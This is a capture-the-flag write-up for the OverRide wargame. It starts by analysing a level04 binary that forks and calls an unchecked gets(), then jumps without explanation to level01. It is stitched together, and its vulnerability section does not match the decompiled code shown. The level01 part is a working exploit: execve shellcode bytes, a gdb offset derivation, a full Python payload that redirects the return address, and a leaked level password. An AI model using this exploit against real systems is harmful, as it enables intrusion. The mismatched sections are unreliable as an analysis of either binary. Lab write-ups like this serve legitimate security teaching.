# Program behavior

The binary prints a string and prompts for a user input. After the user enters an arbitrary string, the program terminate with after printing `child is exiting...`. This indicates that we might deal with forks here.

```bash
level04@OverRide:~$ ./level04 
Give me some shellcode, k
test # provided user input
child is exiting...
level04@OverRide:~$ 
```

# Static analysis 

## Ghidra

After decompiling the binary with Ghidra we can verify our previous assumption by looking up the `main`. Ideed `fork()` is called and the respective child process is prompting for the user input.

**main**
```C
undefined4 main(void)

{
   int iVar1;
   char *pcVar2;
   byte bVar3;
   uint local_a4;
   char local_a0 [128];
   uint local_20;
   uint local_1c;
   long local_18;
   int local_14;
   
   bVar3 = 0;
   local_14 = fork();
   pcVar2 = local_a0;
   for (iVar1 = 0x20; iVar1 != 0; iVar1 = iVar1 + -1) {
      pcVar2[0] = '\0';
      pcVar2[1] = '\0';
      pcVar2[2] = '\0';
      pcVar2[3] = '\0';
      pcVar2 = pcVar2 + ((uint)bVar3 * -2 + 1) * 4;
   }
   local_18 = 0;
   local_a4 = 0;
   if (local_14 == 0) {
      prctl(1,1);
      ptrace(PTRACE_TRACEME,0,0,0);
      puts("Give me some shellcode, k");
      gets(local_a0);
   }
   else {
      do {
          wait(&local_a4);
          local_20 = local_a4;
          if (((local_a4 & 0x7f) == 0) ||
               (local_1c = local_a4, '\0' < (char)(((byte)local_a4 & 0x7f) + 1) >> 1)) {
             puts("child is exiting...");
             return 0;
          }
          local_18 = ptrace(PTRACE_PEEKUSER,local_14,0x2c,0);
      } while (local_18 != 0xb);
      puts("no exec() for you");
      kill(local_14,9);
   }
   return 0;
}
```

In addition we see that the user input is not checked. The variable for it is called `local_a0` and stores up to 128 bytes, but the respective `gets()` call does not check if the user entered string exceeds the memory. There is also no further input sanitization, so this seems to be a good start for an exploit.

## objdump

Further useful information can be obtained for the used variables.

The variable a_user_name that we've identified in the decompiled code is a global variable and we can obtain it's address and size:

```bash
$ objdump -t ./level01 | grep a_user_name
0804a040 g     O .bss	00000064              a_user_name
```

The variable is stored at 0x0804a040 and has the size of 100 bytes (00000064 in hex).

# Vulnerability identification

After decompiling the code with Ghidra and a first analysis we can see, that the first user input for the username is compared against the string 

```bash
dat_wil
```
The password check does not provide a shell or print the required .pass contents to go to the next level.

But the initial analysis reveals two potential vulnerabilities:

1. **Username input:** The program reads user input into a global variable using fgets with a maximum size of 256 bytes. The username verification only compares the first seven characters against the expected username, dat_wil. This means additional data after the expected username does not affect the comparison. However, the size of the destination object is only 100 bytes (theoretically 99 characters of input, as the last byte is reserved for the null-terminator) so the input can cause an out-of-bounds write because the destination is only 100 bytes while fgets is instructed to accept up to 255 characters.
2. **Password input:** The password is read into a 64-byte local stack buffer using fgets with a maximum size of 100 bytes. Since the function can write more data than the buffer can hold, this creates a stack-based buffer overflow. The overflow can corrupt adjacent stack data, including the saved frame pointer and return address.  

The exploitation approach is to investigate whether the overflow allows control over the return address and whether execution can be redirected to code placed in a suitable memory region. The feasibility of executing injected shellcode depends on the binary's memory protections and the target environment.

## Shellcode injection

fgets writes up to 255 bytes from the user input into the variable `a_user_name` and ends it with the null-terminator. Since a_user_name is only 100 bytes large, this allows an out-of-bounds write of up to 156 bytes beyond the variable.
The username verification only checks for the first 7 characters and does not contain a length check for the user input. 
That makes this user input a suitable place to put the shellcode `\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80` which with 23 bytes is short enough to fit into the limit of 100 bytes, even when concatenating the expected username `dat_wil` in front of it to pass the username verification.

## Shellcode address calculation

From the disassembled code 

```bash
8048521:    c7 04 24 40 a0 04 08     movl   $0x804a040,(%esp)
8048528:    e8 43 fe ff ff           call   8048370 <fgets@plt>
```
we know that the address of the first user input is written into `0x804a040` aka `a_user_name`. As the required string to pass the validation has the length of 7 bytes, we can simply try add arbitrary characters afterwards and check the content of the respective memory in gdb.

```gdb
level01@OverRide:~$ gdb -q ./level01 
Reading symbols from /home/users/level01/level01...(no debugging symbols found)...done.
(gdb) break verify_user_pass
Breakpoint 1 at 0x80484a8
(gdb) run
Starting program: /home/users/level01/level01 
********* ADMIN LOGIN PROMPT *********
Enter Username: dat_wilabcdefghijklmnopqrstuvwxyz
verifying username....

Enter Password: 
1234

Breakpoint 1, 0x080484a8 in verify_user_pass ()
(gdb) x/32bx 0x804a040
0x804a040 <a_user_name>:	0x64	0x61	0x74	0x5f	0x77	0x69	0x6c	0x61
0x804a048 <a_user_name+8>:	0x62	0x63	0x64	0x65	0x66	0x67	0x68	0x69
0x804a050 <a_user_name+16>:	0x6a	0x6b	0x6c	0x6d	0x6e	0x6f	0x70	0x71
0x804a058 <a_user_name+24>:	0x72	0x73	0x74	0x75	0x76	0x77	0x78	0x79
```

Our assumption that the input is stored contiguously is confirmed by inspecting the memory in GDB and we obtain `0x804a047` by simply adding the used 7 bytes to the start of the variable address.

`0x0804a040 + 7 = 0x0804a047`

## Return-address overwrite

The second user input is stored in a variable, that only can hold 64 bytes, but the fgets takes up to 100 bytes from the user input. This gives us the possibility to overflow the memory.
In gdb we can check, how we can overwrite the stored address pointers for the respective run:

```gdb
level01@OverRide:~$ gdb -q ./level01 
Reading symbols from /home/users/level01/level01...(no debugging symbols found)...done.
(gdb) run
Starting program: /home/users/level01/level01 
********* ADMIN LOGIN PROMPT *********
Enter Username: dat_wil
verifying username....

Enter Password: 
aaaabbbbccccddddeeeeffffgggghhhhiiiijjjjkkkkllllmmmmnnnnooooppppqqqqrrrrssssttttuuuuvvvvwwwwxxxxyyyyzzzz
nope, incorrect password...


Program received signal SIGSEGV, Segmentation fault.
0x75757575 in ?? ()
(gdb) i r
eax            0x1	1
ecx            0xffffffff	-1
edx            0xf7fd08b8	-134412104
ebx            0x72727272	1920103026
esp            0xffffd710	0xffffd710
ebp            0x74747474	0x74747474
esi            0x0	0
edi            0x73737373	1936946035
eip            0x75757575	0x75757575
eflags         0x10286	[ PF SF IF RF ]
cs             0x23	35
ss             0x2b	43
ds             0x2b	43
es             0x2b	43
fs             0x0	0
gs             0x63	99
```

The register state shows that data from our input has overwritten several saved stack values. Most importantly, EIP contains 0x75757575, demonstrating control over the saved return address.

| Register | Value | Interpretation |
| -------- | ----- | -------------- |
| EBX | 0x72727272 | Overwritten with rrrr |
| EDI | 0x73737373 | Overwritten with ssss |
| EBP | 0x74747474 | Overwritten with tttt |
| EIP | 0x75757575 | Instruction pointer overwritten with uuuu |

The instruction pointer (EIP) identifies the address of the next instruction to execute on 32-bit x86. By overwriting the saved return address, the overflow can redirect control flow when the vulnerable function returns.  

The next step is to establish the exact offset to the saved return address and verify the location and accessibility of the intended destination. 
```
aaaa  0–3
bbbb  4–7
cccc  8–11
...
ssss  72–75
tttt  76–79
uuuu  80–83
```
The first byte of EIP is reached after 80 bytes of input. The four bytes at offsets 80–83 overwrite EIP with 0x75757575 (uuuu). This is our necessary offset.


# Payload explanation

```bash
(python -c 'import struct, sys, time; \
target = struct.pack("<I", 0x0804a047); \
input1 = "dat_wil" + "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80"; \
input2 = "B"*80 + target; \
sys.stdout.write(input1 + "\n"); \
sys.stdout.flush(); \
time.sleep(0.5); \
sys.stdout.write(input2 + "\n"); \
sys.stdout.flush()'; cat) | ./level01
```

* input1 contains the string to bypass the username verification and a shellcode to spawn a shell
* input1 is sent first because the program requests the username before the password
* input2 contains the offset to override the instruction pointer eip and the address to our injected shellcode
* The delay and flush() calls help ensure that the first input is delivered before the second input is written.
* The trailing cat keeps the pipe's input open, which can be useful if the spawned shell needs to receive further commands interactively.

```bash
cat /home/users/level02/.pass
```

and is

```
PwBLgNa8p8MTKW57S7zxVAQCxnCpV8JqTTs9XEBv
```